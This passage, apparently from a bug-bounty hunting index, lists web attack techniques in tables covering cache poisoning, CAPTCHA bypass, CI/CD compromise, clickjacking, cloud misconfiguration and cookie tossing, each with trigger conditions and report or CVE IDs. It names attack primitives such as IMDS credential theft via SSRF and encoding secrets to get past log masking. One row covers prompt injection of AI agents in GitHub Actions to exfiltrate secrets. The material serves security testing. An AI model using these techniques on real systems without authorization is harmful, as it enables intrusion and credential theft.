| Account-switch return_url open redirect | post-auth account-switch / SSO handoff accepts arbitrary return_url | hunt-business-logic.md → Additional Business Logic Patterns | H1 #390663 |
| Business-feature SSRF (URL-fetch, redirect-recheck gap) | oEmbed / image import / video convert / integration validate / webhook-test fetches attacker URL; initial filter not re-checked on redirect | hunt-business-logic.md → Payload & Detection Patterns | H1 #91816, #16571, #3383079 |
| Math.random multipart-boundary injection | client RNG builds multipart boundary; recovered from echo, predicts server-built payment POST | hunt-business-logic.md → Additional Business Logic Patterns | H1 #2913312 |
| Normalization-mismatch equality-guard bypass | business rule compares raw strings; DB lookup normalizes trailing whitespace / %20 / %00 | hunt-business-logic.md → Additional Business Logic Patterns | H1 #145745 |
| CAPTCHA HTTP-method-swap bypass | captcha gate bound to one verb; same path with PUT/PATCH/DELETE skips it | hunt-business-logic.md → Additional Business Logic Patterns | H1 #206653 |
| Premium / plan-tier client-side gate bypass | force-browse premium endpoints; toggle verified/isPremium booleans; refund retention after cancel | hunt-business-logic.md → Additional Business Logic Patterns | H1 #3591764 |
| Coupon reusability / HPP multi-code | same coupon applied twice; multiple codes via parameter pollution | hunt-business-logic.md → Additional Business Logic Patterns | - |
| Verification-entitlement at invite boundary | 2FA / verification gate enforced at creation but not at collaborator-admit / receive | hunt-business-logic.md → Disclosed Report Citations | H1 #2571981 |
| Password-policy silent fail-open | complexity rule not enforced server-side; letters-only accepted | hunt-business-logic.md → Disclosed Report Citations | H1 #255708 |
| Admin zip-import leftover artifact RCE | admin channel/import extracts zip into web-accessible cache path | hunt-business-logic.md → Disclosed Report Citations | H1 #236607 |

---

## Cache Poison

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Unkeyed X-Forwarded-Host / X-Forwarded-Port / X-Forwarded-URL reflected into cached HTML | CDN caches responses while origin reflects unkeyed forwarding headers into asset links, canonicals, or HTML | hunt-cache-poison.md → Disclosed Report Citations | H1 #504514, #1010858, #1096609, #1346618, #429747, #394016, #303730 |
| Classic Web Cache Deception via static-extension path append | authenticated dynamic route serves content under a .css/.js/.jpg-looking URL suffix; cache rule keys on extension, not auth state or response Content-Type | hunt-cache-poison.md → Disclosed Report Citations | H1 #1271944, #631589, #397508, #439021 |
| CSRF-token / username cache deception → ATO | cacheable 200/404 pages without Cache-Control/Pragma/Expire expose per-user CSRF token + username header to a region-scoped cache HIT | hunt-cache-poison.md → Disclosed Report Citations | H1 #260697 |
| Cache-key injection / keyed-fragment collision | proxy_cache_key concatenates fragments with no delimiters before hashing; two URI+header combos can produce an identical byte string | hunt-cache-poison.md → Disclosed Report Citations | YesWeHack public research (Alex Brumen) |
| Cache-key collision ACL-bypass cache deception (no victim interaction) | admin/localhost-guarded page already cached; attacker blocked at ACL but split-path + Accept-fragment request collides the stored key | hunt-cache-poison.md → Real Impact Examples | YesWeHack public research |
| Cache-key cross-scheme stored XSS | cache key starts with $scheme$host; unvalidated Host accepted; ports 80/443 serve identical content without redirect; Host reflected into script src | hunt-cache-poison.md → Bypass Techniques | YesWeHack public research |
| Authorization-header edge-bypass → inner origin cache poison | Origin Cache Control makes the edge CDN return CF-Cache-Status: BYPASS for Authorization requests while the inner origin cache has no equivalent rule and still stores | hunt-cache-poison.md → Bypass Techniques | YesWeHack public research |
| Oversized unkeyed header → cached 400 DoS | large custom header forces an origin 400; cache stores the error under a key that ignores the oversized header | hunt-cache-poison.md → Disclosed Report Citations | H1 #1183263 |
| Invalid Content-Type cached DoS + PURGE amplification | unauthenticated page caches an invalid Content-Type error; PURGE method available to re-trigger/amplify | hunt-cache-poison.md → New Case Studies | GitHub |
| HTTP request smuggling → cache poisoning | front-end/back-end CL.TE desync delivers an unkeyed poison header past WAF stripping; off-site redirect response becomes the cached entry for the next visitor | hunt-cache-poison.md → Disclosed Report Citations | H1 #919175 |
| Method-override / GCS cache bleed | X-HTTP-Method-Override (or equivalent) changes the origin response while the cache key ignores the override | hunt-cache-poison.md → Case Reference | GitLab |
| Next.js RSC / SSG cache confusion via middleware headers | Next.js app; X-Middleware-Prefetch / X-Middleware-Skip / X-Invoke-Path / RSC headers poison SSG/SSR cache | hunt-cache-poison.md → Advanced Methodology Engines | - |
| Laravel X-Original-URL / X-Rewrite-URL rewrite cache poison | Laravel with URL rewrite middleware reflecting X-Original-URL / X-Rewrite-URL into the cached response | hunt-cache-poison.md → Advanced Methodology Engines | - |
| Rails Rack X-Forwarded-Scheme infinite-redirect DoS | Rails/Rack app; X-Forwarded-Scheme reflected into a Location redirect loop that the cache stores | hunt-cache-poison.md → Advanced Methodology Engines | - |
| Encoded-dot / Unicode / fullwidth host validation bypass | origin validates Host hostname but not percent-encoded, Unicode, or fullwidth variants | hunt-cache-poison.md → Advanced Methodology Engines | - |
| CRLF header-smuggling duplicate poison header past WAF | WAF strips a single X-Forwarded-Host; a CRLF-embedded duplicate header survives into the origin | hunt-cache-poison.md → Advanced Methodology Engines | - |
| CPDoS via first-request key collision | attacker races the first cache fill with a split URI+header request whose concatenated key collides a legitimate path; stores 404/400 for all users | hunt-cache-poison.md → Real Impact Examples | YesWeHack public research |
| Surrogate-Control TTL extension of poison | Surrogate-Control max-age overrides/extends the poison lifetime; selective purge abuse | hunt-cache-poison.md → New Case Studies | Fastly |
| Multi-tenant shared-cache contamination | SaaS platform shares a cache pool across tenants; poison from tenant A is served to tenant B | hunt-cache-poison.md → New Case Studies | Zendesk |
| API response cached per resource not per user → PII leak | recommendation/API responses cached by content ID without Vary on auth/user | hunt-cache-poison.md → New Case Studies | Netflix |
| X-Forwarded-Prefix path traversal → OAuth token cache poison | prefix trusted for path building; OAuth token endpoint response cached under attacker-influenced path | hunt-cache-poison.md → New Case Studies | PayPal |
| AEM Cloud /.rum edge-worker package-CDN stored XSS | AEM Cloud; dual JSDelivr (case-sensitive) / Unpkg (case-insensitive) backends behind one long-TTL Fastly edge cache; backend-specific path difference makes the cached variant the attacker's | hunt-cache-poison.md → Disclosed Report Citations | Adam Kues, slcyber.io |
| Sitecore Xaml AddToCache pre-auth reflection poison | Sitecore XP; XamlPageHandlerFactory __PARAMETERS reflection invoke; Cacheable/VaryBy* item fields control key composition | hunt-cache-poison.md → Disclosed Report Citations | CVE-2025-53693, CVE-2025-53694, CVE-2025-53691 |
| Path-normalization Web Cache Deception Armor bypass | Cloudflare-fronted origin; edge vs origin path normalization disagree on traversal suffixes | hunt-cache-poison.md → Case Reference | Kettle |
| X-Forwarded-For localization reflection → cached XSS | X-Forwarded-For drives locale detection reflected unescaped into the cached page | hunt-cache-poison.md → New Case Studies | Steam |
| Client-ID header missing from cache key → mobile config poison | API gateway config responses keyed without the client-identity header | hunt-cache-poison.md → New Case Studies | Uber |
| Shared search-widget X-Forwarded-Host supply-chain poison | third-party search infrastructure reflects X-Forwarded-Host; every embedding site loads the poisoned widget | hunt-cache-poison.md → New Case Studies | Algolia |
| Invalid Authorization → cached 403 DoS on downloads | installer/download path; invalid Authorization header returns a 403 that the CDN caches | hunt-cache-poison.md → New Case Studies | Exodus Wallet |
| Error-path caching (403/404/500 under-tested) | error responses cached without cache-buster hygiene while traffic focuses on 200 paths | hunt-cache-poison.md → 20 Expert Tips | - |
| Framework-specific poison-header set | framework fingerprint matches Next.js middleware headers, Django X-Forwarded-Proto/Port/Prefix, Laravel rewrite headers, or Rack scheme header | hunt-cache-poison.md → Advanced Methodology Engines | - |

---

## Captcha Bypass

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| CAPTCHA field omission (no server-side validation) | form POST accepted with g-recaptcha-response / h-captcha-response / cf-turnstile-response / captcha field stripped entirely | hunt-captcha-bypass.md → Bypass Techniques | H1 #124173, #246801 |
| Empty / null / dummy token accepted | CAPTCHA field present but empty, null, 0, undefined, "x", or whitespace still passes | hunt-captcha-bypass.md → Bypass Techniques | H1 #246801 |
| Token replay (no single-use enforcement) | one valid token/answer submitted repeatedly, across sessions, after TTL | hunt-captcha-bypass.md → Bypass Techniques | H1 #1655629, #223324, #739737 |
| Token / action / session rebinding | token minted for action A or session X accepted on action B / session Y | hunt-captcha-bypass.md → Bypass Techniques | H1 #223324 |
| IP-header counter reset on reactive CAPTCHA | CAPTCHA appears only after N failures; rotating X-Forwarded-For / X-Real-IP / X-Originating-IP / True-Client-IP / CF-Connecting-IP resets the counter | hunt-captcha-bypass.md → Bypass Techniques | H1 #210417, CVE-2022-2913 |
| Alternate unguarded API / mobile / legacy path | same action available via JSON, mobile, or legacy endpoint without the CAPTCHA field | hunt-captcha-bypass.md → Bypass Techniques | H1 #642498, CVE-2026-5415 |
| Response manipulation / replay of solved state | challenge validity asserted via a JSON response body or cookie the attacker can rewrite or replay | hunt-captcha-bypass.md → Bypass Techniques | H1 #642498 |
| Race window in single-use validation | "used" flag set after the action completes; concurrent submits all pass | hunt-captcha-bypass.md → Common Root Causes | - |
| reCAPTCHA v3 score / action misconfig | low accepted score, score ignored, action not validated server-side, score evaluated client-side, or sitekey swap | hunt-captcha-bypass.md → Bypass Techniques | - |
| Custom math / OCR captcha auto-solving | custom math captcha or finite image set readable and solvable by script | hunt-captcha-bypass.md → Bypass Techniques | H1 #224342, #229584, CVE-2025-1262 |
| Audio / accessibility captcha speech-to-text solve | audio challenge available alongside the visual CAPTCHA | hunt-captcha-bypass.md → Payload & Detection Patterns | H1 #3441 |
| WordPress Advanced Google reCAPTCHA math bypass | WordPress with Advanced Google reCAPTCHA plugin ≤1.27 | hunt-captcha-bypass.md → Disclosed Report Citations | CVE-2025-1262 |
| bestwebsoft Google Captcha auth bypass by spoofing | WordPress with bestwebsoft Google Captcha plugin ≤1.78 | hunt-captcha-bypass.md → Disclosed Report Citations | CVE-2025-24628 |
| Drupal CAPTCHA token-lifecycle reuse | Drupal with CAPTCHA module <1.17.0 or <2.0.10 | hunt-captcha-bypass.md → Disclosed Report Citations | CVE-2026-3214 |
| WP Captcha PRO passwordless temporary-login AJAX | WP Captcha PRO ≤5.38; authenticated Subscriber+ | hunt-captcha-bypass.md → Disclosed Report Citations | CVE-2026-5415 |
| Session-stored captcha value forge / reuse | answer or validity flag stored client-side in a cookie or localStorage | hunt-captcha-bypass.md → Attack Surface Signals | - |
| Client-side-only reactive branch trust | JS enforces CAPTCHA only after failed attempts or on a risk flag; server trusts a client-supplied value | hunt-captcha-bypass.md → Attack Surface Signals | - |
| Login CSRF + captcha bypass combo | g-recaptcha bypass on login combined with missing anti-CSRF token | hunt-captcha-bypass.md → Disclosed Report Citations | H1 #835142 |

---

## CI/CD

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| pull_request_target untrusted-checkout RCE ("Pwn Request") | workflow triggers on pull_request_target / workflow_run / issue_comment and checks out PR head or interpolates github.event.* into run:/env: | hunt-cicd.md → Crown Jewel Targets | H1 #3619287, #3619288, #2471956, CVE-2025-47928 |
| Expression injection via PR title/branch/issue body | ${{ github.event.pull_request.title }} / .body / head.ref / comment.body lands inside a run:| shell step | hunt-cicd.md → Step-by-Step Hunting Methodology | H1 #2471956, CVE-2022-2251 |
| GITHUB_TOKEN persist-credentials .git/config theft | actions/checkout without persist-credentials: false; running code reads base64 token from .git/config | hunt-cicd.md → Crown Jewel Targets | H1 #3619288, #3619287 |
| Log-masking bypass via encoding (base64/xxd/rot13) | secrets echoed through base64 / xxd -p / rot13 defeat ::add-mask::; multiline secrets unmasked | hunt-cicd.md → Bypass Techniques | H1 #2471956 |
| Self-hosted runner non-ephemeral compromise | self-hosted runner attached to public repo; "Cleaning the repository" in run logs; no fork-PR approval gate | hunt-cicd.md → Crown Jewel Targets | - |
| safe-to-test label gate bypass | label-gated pull_request_target workflow; race label→push or trigger via issue_comment/workflow_run | hunt-cicd.md → Bypass Techniques | - |
| Jenkins unauth Script Console RCE | GET /script or /scriptText reachable without auth; Groovy console returns command output | hunt-cicd.md → Crown Jewel Targets | H1 #1492447, #1125329, #258117, #579760 |
| Jenkins CLI @file at-expansion file read → RCE | Jenkins with CLI enabled and at-file expansion; connect-node '@"/path"' error-reflects file lines | hunt-cicd.md → Bypass Techniques | CVE-2024-23897 |
| Jenkins CLI WebSocket CSWSH | ws://jenkins/cli?remoting=false with victim UUID Session header | hunt-cicd.md → Step-by-Step Hunting Methodology | CVE-2024-23898 |
| GitLab CI job-token registry / variables abuse | CI_JOB_TOKEN usable for docker login/push or /api/v4/projects/<id>/variables; token outlives job via /jwt/auth | hunt-cicd.md → Crown Jewel Targets | CVE-2024-8641, CVE-2024-12570 |
| GitLab runner cache path-traversal poisoning | cache key containing ../<victim-project-id>/<key> with pull/push policy | hunt-cicd.md → Crown Jewel Targets | H1 #301432, CVE-2017-0918 |
| GitLab MR re-targeting pipeline identity swap | MR retargeting causes pipeline to run as another user | hunt-cicd.md → Disclosed Report Citations | CVE-2024-5655 |
| GitLab blocked-user hung-job token reuse | blocked user retains git access via hung-job CI/CD token | hunt-cicd.md → Disclosed Report Citations | H1 #497047, CVE-2019-15589 |
| GitLab Runner DOCKER_AUTH_CONFIG / branch-name command injection | runner variable or branch name reaches shell command | hunt-cicd.md → Disclosed Report Citations | CVE-2022-2251, CVE-2020-13347 |
| Terraform tfstate secret exposure | .tfstate committed to git or world-readable in S3/GCS; contains aws_secret_access_key / passwords / private keys | hunt-cicd.md → Crown Jewel Targets | - |
| Terraform plan-log secret bleed | state file itself blocked but plan/apply diffs in CI logs still expose secret attribute values | hunt-cicd.md → Bypass Techniques | - |
| Actions artifact / debug-artifact token leak | actions/upload-artifact or CodeQL debug artifact retains ghs_ token, .env, or private keys | hunt-cicd.md → Crown Jewel Targets | CVE-2025-24362 |
| Actions cache poisoning of release jobs | fork-PR job poisons shared Actions cache (configuration-cache-* / node_modules) consumed by main-branch release | hunt-cicd.md → Bypass Techniques | H1 #2410111, CVE-2023-30853 |
| Compromised / floating third-party action supply chain | uses: action@<tag> floating or @main; unregistered namespace; compromised tag | hunt-cicd.md → Common Root Causes | H1 #1439355, CVE-2025-30066 |
| Cloud OIDC trust-policy sub too broad | ACTIONS_ID_TOKEN_REQUEST_URL present; assume-role-with-web-identity trust sub matches only repo:owner/name | hunt-cicd.md → Common Root Causes | - |
| AI-agent-in-Actions prompt injection | Claude Code / Copilot agent action processes untrusted input and can exfiltrate secrets or push commits | hunt-cicd.md → Related Skills & Chains | H1 #3387969, #3556799, #3544297 |
| Argo CD unauth-pod Redis reachability priv-esc | Argo CD instance; unauth pod can reach Redis used by cluster-controller | hunt-cicd.md → Disclosed Report Citations | CVE-2024-31989 |
| Argo CD CSRF via non-JSON content-type | Argo CD endpoints that trust form-encoded / non-JSON bodies for state-changing ops | hunt-cicd.md → Disclosed Report Citations | CVE-2024-22424 |

---

## Clickjacking

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Reverse tabnabbing via target=_blank missing noopener | links with target="_blank" and no rel="noopener" / "noreferrer" | hunt-clickjacking.md → Reverse Tabnabbing | H1 #260278 |
| X-Frame-Options ALLOW-FROM ignored by Chrome | response ships X-Frame-Options: ALLOW-FROM (deprecated, Chrome ignores) | hunt-clickjacking.md → Disclosed Report Citations | H1 #591432, #658217 |
| SAMEORIGIN partial deployment per-endpoint gap | front page has SAMEORIGIN but individual endpoints (bookmark, event, review, biz_attribute, reservation) lack it | hunt-clickjacking.md → Disclosed Report Citations | H1 #214087, #227837, #264125, #305128, #355859 |
| 403 / debug pages lacking framing headers | forbidden, error, or debug responses ship without X-Frame-Options / frame-ancestors while main app has them | hunt-clickjacking.md → Disclosed Report Citations | H1 #225555 |
| Sandbox framebuster bypass | framebuster JS defeated by sandbox="allow-top-navigation allow-same-origin allow-scripts" (or subset allow-forms/allow-scripts/allow-popups/allow-modals) | hunt-clickjacking.md → Disclosed Report Citations | H1 #688546, #347782, #270454, #783191 |
| history.length polling + onbeforeunload framebuster bypass | JS framebuster using top!=self or unload handlers; defeated by onbeforeunload stub + history.length poll | hunt-clickjacking.md → Step-by-Step Hunting Methodology | H1 #658217 |
| html2canvas + history.length credential harvesting | OAuth authorize / settings page framable; html2canvas screenshots page while history.length detects navigation | hunt-clickjacking.md → Disclosed Report Citations | H1 #737625 |
| Double-framing / origin confusion SAMEORIGIN bypass | SAMEORIGIN-only defense (no frame-ancestors); works in Safari/IE lacking CSP2; A→B→A chain | hunt-clickjacking.md → Disclosed Report Citations | H1 #85624 |
| IE-only frameset CSP frame-ancestors bypass | target framed via <frameset><frame> instead of iframe; CSP2 frame-ancestors not enforced in IE | hunt-clickjacking.md → Disclosed Report Citations | H1 #337219, #289246 |
| DoubleClickjacking (cross-window double-click) | OAuth authorize / consent flow framable; popup closes on first click, second click hits Authorize; XFO does not prevent | hunt-clickjacking.md → Disclosed Report Citations | H1 #3287060 |
| Multi-click (3+) pointer-events:none chain | multi-step action requiring 3+ clicks; layered pointer-events:none overlays guide victim clicks | hunt-clickjacking.md → Disclosed Report Citations | H1 #338569 |
| Keystroke hijacking via invisible iframe overlay | login/password forms framable; invisible iframe + zero-opacity input captures typing | hunt-clickjacking.md → Disclosed Report Citations | H1 #405342 |
| Clickbandit clip-path / transform automation | framable page needing precise button alignment; clip-path clipping + transform-origin + postMessage click tracking | hunt-clickjacking.md → Disclosed Report Citations | H1 #1149144, #201848, #204198 |
| Iframe CSRF nonce regeneration bypass | WordPress (or similar) editor/settings framable; same-origin iframe loads a fresh CSRF nonce for the attacker's submit | hunt-clickjacking.md → Disclosed Report Citations | H1 #388254 |
| Self-XSS → exploitable XSS upgrade via clickjacking | self-XSS page (search param, API console) framable; victim interaction triggers the stored/reflected XSS | hunt-clickjacking.md → Disclosed Report Citations | H1 #1221942, #953579 |
| Double-embed path XFO bypass | platform with double path-suffix framing exception (e.g. /a/ID/embed/embed) | hunt-clickjacking.md → Disclosed Report Citations | H1 #892289 |
| Frame-counting side channel | framed upload/redirect endpoint; polling contentWindow.frames.length detects navigation inside the frame | hunt-clickjacking.md → Disclosed Report Citations | H1 #892289 |
| Clipboard API XSS delivery | victim can be induced to copy then paste; navigator.clipboard.writeText plants payload | hunt-clickjacking.md → Disclosed Report Citations | H1 #892289 |
| Sandbox removal via JS after load | sandboxed iframe loadable from attacker page; setTimeout removes sandbox attribute post-load | hunt-clickjacking.md → Disclosed Report Citations | H1 #892289 |
| Drag-and-drop + paste XSS chain | framed page + drag of attacker-controlled image that copies red text → paste triggers XSS | hunt-clickjacking.md → Disclosed Report Citations | H1 #892289 |
| OAuth error page credential reflection + framing | OAuth error page reflects tokens/credentials from failed logins and is framable | hunt-clickjacking.md → Disclosed Report Citations | H1 #639682 |
| Twitter Player Card wormable clickjacking | Player Card / social embed surface; SAMEORIGIN bypass via A→B→A; CSP gaps in Safari/IE | hunt-clickjacking.md → Disclosed Report Citations | H1 #85624 |
| Viral DM truncation + redirect chain worm | link truncation in DMs + logout redirect + credential capture + OAuth app install sequence | hunt-clickjacking.md → Disclosed Report Citations | H1 #643274 |
| Desktop app CDP clickjacking | Electron/Chrome-based desktop app with exposed remote-debugging port; JS port scan + clickjack file download | hunt-clickjacking.md → Disclosed Report Citations | H1 #1274695 |
| Desktop security product UI framing | cert warnings, Safe Money prompts, phishing-alert dialogs framable | hunt-clickjacking.md → Disclosed Report Citations | H1 #463695 |
| Third-party session recording exfil channel | Inspectlet (or similar) session recorder present; records victim session including geo/IP | hunt-clickjacking.md → Disclosed Report Citations | H1 #998555 |
| Rocket.Chat admin /admin/users framing | self-hosted chat admin panel framable; hidden click bans users / changes roles | hunt-clickjacking.md → Crown Jewel Targets | H1 #728004 |
| Yelp biz_attribute / reservation framing | business attribute editing or reservation page framable; unauthorized edits or bookings | hunt-clickjacking.md → Crown Jewel Targets | H1 #227837, #355859 |
| Donation / PayPal meta-refresh timing framing | donation or payment gateway page with meta-refresh + redirect chain framable | hunt-clickjacking.md → Disclosed Report Citations | H1 #921709 |
| Account deactivation via framing | account deactivate / disconnect / delete action reachable via framable GET or one-click POST | hunt-clickjacking.md → Crown Jewel Targets | H1 #971234 |
| Review removal endpoint framing | review delete / moderation action framable | hunt-clickjacking.md → Crown Jewel Targets | H1 #965141 |
| SVG filter multi-step clickjacking (Clickjacking 2.0) | framable multi-step flow (dialog→checkbox→loading→success) with stable pixel-diagnostic states; CSP may block JS but allows style filter:url() | hunt-clickjacking.md → Step-by-Step Hunting Methodology | Google VRP $3133.70 (rebane2001) |
| SVG fake-captcha secret-code exfil | framable read-only API endpoint / document viewer / recovery-code page displaying a secret; feDisplacementMap distorts it into a captcha the victim retypes | hunt-clickjacking.md → Step-by-Step Hunting Methodology | Google VRP $3133.70 |
| SVG grey-text hiding credential steering | password / email-change form framable with grey placeholders or red validation text; feComposite+feColorMatrix matte hides non-user text | hunt-clickjacking.md → Step-by-Step Hunting Methodology | Google VRP $3133.70 |
| SVG pixel-read logic-gate circuits | multi-state flow whose states are readable as pixel colors; feTile/feComposite/feBlend implement NOT/AND/OR/XOR overlay gates | hunt-clickjacking.md → Step-by-Step Hunting Methodology | Google VRP $3133.70 |
| SVG QR-code exfil channel | secret read via filter pixels; result encoded as scannable QR (feDisplacementMap + Reed-Solomon tables); "scan to verify" UX | hunt-clickjacking.md → Step-by-Step Hunting Methodology | Google VRP $3133.70 |
| DOM-based extension clickjacking (password-manager autofill) | attacker page hosts matching autocomplete inputs; extension-injected autofill UI hidden via opacity/overlay/pointer-events; cookie-banner or fake-captcha as bait | hunt-clickjacking.md → Step-by-Step Hunting Methodology | Marek Tóth, DEF CON 33 |
| web_accessible_resources iframe extension clickjack | extension exposes HTML via WAR without matches + frame-ancestors 'none'; load into opacity:0 iframe | hunt-clickjacking.md → Step-by-Step Hunting Methodology | NordPass $10k |
| Passkey signed-assertion hijacking via extension clickjacking | WebAuthn challenge not session-bound; XSS rewrites assertion endpoint; hidden passkey dialog; one click delivers reusable signed assertion | hunt-clickjacking.md → Step-by-Step Hunting Methodology | Marek Tóth, DEF CON 33 |
| Permission hijacking at scale via widget supply-chain | widely-embedded chat/support widget iframe ships allow="camera *; microphone *; clipboard-*; display-capture *"; vendor admin/marketplace/customization surface has one injection | hunt-clickjacking.md → Step-by-Step Hunting Methodology | Alberto Fernandez-de-Retana (LiveChat / Glassix) |
| Widget message type-field local-scheme render XSS | chat widget; numeric message type field tampered until data:/srcdoc: renders as iframe; vendor CSP may whitelist a bypassable Google/Angular endpoint | hunt-clickjacking.md → Disclosed Report Citations | Glassix class |
| Minimized-widget no-origin iframe top-level render | widget minimized-state iframe has no dedicated origin; injection renders into embedding page's top-level document | hunt-clickjacking.md → Disclosed Report Citations | LiveChat class |
| javascript: protocol iframe src XSS delivery | iframe src accepts javascript: protocol; background-image visual cloning | hunt-clickjacking.md → Disclosed Report Citations | H1 #1171403 |
| Empty Authorization header CSRF middleware bypass | CSRF middleware skips requests that carry an (empty) Authorization header; framed POST still sends credentials | hunt-clickjacking.md → Payload Templates | - |
| Mobile subdomain distinct iframe behavior | m.* / mobile.* subdomain with different viewport, touch, or CSP framing behavior | hunt-clickjacking.md → Attack Surface Signals | - |
| Fragment-routed SPA endpoint framing gap | SPA action reachable only via #/path fragment; header checks never see the fragment route | hunt-clickjacking.md → Attack Surface Signals | - |

---

## Cloud Misconfig

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Public S3 bucket read / list | bucket root returns ListBucketResult or objects fetchable unauthenticated; ACL/policy grants AllUsers READ | hunt-cloud-misconfig.md → Crown Jewel Targets | H1 #57505, #94502, #98819, #128088, #129381, #1474017, #194142, #202725, #507097, #809212, #819278, #881004 |
| Writable S3 bucket (AuthenticatedUsers WRITE) | anonymous or any-AWS-account can PUT a marker object | hunt-cloud-misconfig.md → Crown Jewel Targets | H1 #207053, #98819 |
| S3 / CloudFront unclaimed-bucket takeover | CNAME or CloudFront origin points at a bucket that returns 404 NoSuchBucket; register the bucket and serve content on the victim hostname | hunt-cloud-misconfig.md → Crown Jewel Targets | H1 #1102537, #1285598, #1777077, #2262939 |
| Cloud credentials in JS bundles / installers / artifacts | AKIA… / AIza… / Azure SAS sig= sv= se= patterns in JS, MSI, secrets.yml, or webpack; key validates via get-caller-identity | hunt-cloud-misconfig.md → Crown Jewel Targets | H1 #983331, #1717210, #3017105, #1704035, #2401648, #1368690, #456997, #2107680, #440629 |
| SSRF → AWS IMDS credential theft | any URL-fetch feature (image proxy, webhook, PDF, XML) reaches 169.254.169.254; AccessKeyId / SecretAccessKey / Token returned; get-caller-identity succeeds | hunt-cloud-misconfig.md → Crown Jewel Targets | H1 #1624140, #508459, #2697592, CVE-2021-22969 |
| IMDSv2 token-PUT path | IMDSv2 required; PUT /latest/api/token then reuse token header on metadata GET | hunt-cloud-misconfig.md → Step-by-Step Hunting Methodology | - |
| Public GCP GCS bucket | storage.googleapis.com/<bucket> returns ListBucketResult for allUsers | hunt-cloud-misconfig.md → Crown Jewel Targets | H1 #176013, #1102546 |
| Firebase / Firestore open database | <project>.firebaseio.com/.json returns data unauthenticated; Firestore public rules; prove read AND write | hunt-cloud-misconfig.md → Crown Jewel Targets | H1 #684099, #736283, #1065134 |
| Cloud Run allUsers invoker | Cloud Run service bound to roles/run.invoker on allUsers or allAuthenticatedUsers | hunt-cloud-misconfig.md → Crown Jewel Targets | - |
| Public HashiCorp Vault | Vault endpoint reachable without auth | hunt-cloud-misconfig.md → Disclosed Report Citations | H1 #519044 |
| Azure blob public container | ?restype=container&comp=list returns blob list unauthenticated | hunt-cloud-misconfig.md → Crown Jewel Targets | - |
| Azure error-oracle container enumeration | ResourceNotFound vs BlobNotFound distinguishes absent from private; dictionary-scan container names | hunt-cloud-misconfig.md → Bypass Techniques | - |
| Azure blob soft-deleted version retrieval | include=versions with x-ms-version header retrieves soft-deleted / non-current blobs | hunt-cloud-misconfig.md → Bypass Techniques | - |
| Overly-permissive SAS token in public repo | long-expiry broad-perm SAS (sig= sv= se=) committed to a public repo | hunt-cloud-misconfig.md → Bypass Techniques | - |
| Status-code false-negative private objects | 403 on bucket root but known keys (/.env, /.git/config, backup*, terraform.tfstate) still fetchable; empty-AWS-account ACL grants | hunt-cloud-misconfig.md → Bypass Techniques | - |
| IMDS allowlist bypass (DNS rebind / gopher / CRLF / IP encoding) | SSRF filter blocks 169.254.169.254; DNS rebinding, gopher://, dict://, CRLF injection, IP decimal/hex, or redirect widening | hunt-cloud-misconfig.md → Bypass Techniques | CVE-2021-22969 |
| S3 virtual-host vs path-style endpoint bypass | WAF or block-page on primary endpoint; path-style or alternate-region endpoint still open | hunt-cloud-misconfig.md → Bypass Techniques | - |
| Public RDS snapshot | aws rds describe-db-snapshots --include-public returns a snapshot with restore=all | hunt-cloud-misconfig.md → Crown Jewel Targets | - |
| Lambda function URL AuthType=NONE | https://<url-id>.lambda-url.<region>.on.aws/ serves data with no Authorization | hunt-cloud-misconfig.md → Crown Jewel Targets | - |
| GuardDuty S3 Block Public Access explicit-allow bypass | BPA enabled but an explicit allow in the bucket policy still grants public access | hunt-cloud-misconfig.md → Common Root Causes | AWS-2023-002 |
| Firebase project id recovered from app JS | apiKey / projectId extracted from front-end JS config; RTDB URL derived as <project>.firebaseio.com | hunt-cloud-misconfig.md → Bypass Techniques | - |

---

## Cookie Tossing

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Parent-domain cookie toss via sibling subdomain write | any cookie-write primitive on a sibling subdomain (stored/self-XSS, CRLF, postMessage→document.cookie); session/state cookie lacks __Host- | hunt-cookie-tossing.md → Crown Jewel Targets | H1 #97292, #1081167, #3321406 |
| Session fixation (no rotation on login) | pre-auth session ID unchanged before vs after login; plant known sid, victim authenticates, attacker replays | hunt-cookie-tossing.md → Crown Jewel Targets | H1 #237184, #1181962, #2421, #1486341, #737058, #1329434, #135797, CVE-2021-32676 |
| Path-scoped shadowing of sensitive routes | attacker cookie with deeper Path (e.g. /api/billing) sorted first on that route; victim payment/2FA/OAuth submits bind to attacker account | hunt-cookie-tossing.md → Crown Jewel Targets | - |
| Self-XSS amplification via path-scoped toss | self-XSS route; toss attacker session cookie path-scoped so payload runs under attacker identity in target origin | hunt-cookie-tossing.md → Crown Jewel Targets | CVE-2024-28233 |
| OAuth / multi-step flow hijack via state toss | toss state / CSRF / 2FA cookies per flow step; victim completes a step against attacker-held state; attacker claims resulting code | hunt-cookie-tossing.md → Crown Jewel Targets | CVE-2024-21583, H1 #3321406 |
| Cookie bombing client-side DoS | flood parent domain with oversized cookies past header-length limit | hunt-cookie-tossing.md → Crown Jewel Targets | H1 #97292 |
| Domain= scoping on session cookies | Set-Cookie with Domain= spanning subdomains on session/state cookies | hunt-cookie-tossing.md → Common Root Causes | CVE-2024-21583 |
| Server trusts only first/last duplicate cookie | same cookie name sent twice with different values; server reads one position, ignores Path ordering | hunt-cookie-tossing.md → Common Root Causes | - |
| CRLF / header-injection cookie-write gadget | %0d%0a reflected on any sibling subdomain emits Set-Cookie to parent domain | hunt-cookie-tossing.md → Common Root Causes | H1 #97292 |
| postMessage → document.cookie cookie-write gadget | origin-unvalidated postMessage (or GA cookieName injection) writes arbitrary non-HttpOnly cookies | hunt-cookie-tossing.md → Common Root Causes | H1 #1081167 |
| PHP __Host- prefix percent-decode forgery | PHP percent-decoded cookie names (__%48ost- == __Host-) | hunt-cookie-tossing.md → Bypass Techniques | CVE-2020-7070 |
| PHP __Host- dot-to-underscore mangling | PHP rewrites ..Host- to __Host- | hunt-cookie-tossing.md → Bypass Techniques | CVE-2022-31629 |
| Rack / Rails percent-encoded prefix forgery | %5f%5fHost- decoded by Rack/Rails treated as __Host- | hunt-cookie-tossing.md → Bypass Techniques | CVE-2020-8184 |
| Java $Version=1 legacy cookie split smuggling | Tomcat/Jetty $Version=1 parsing splits cookie strings; forges __Host- pairs | hunt-cookie-tossing.md → Bypass Techniques | - |
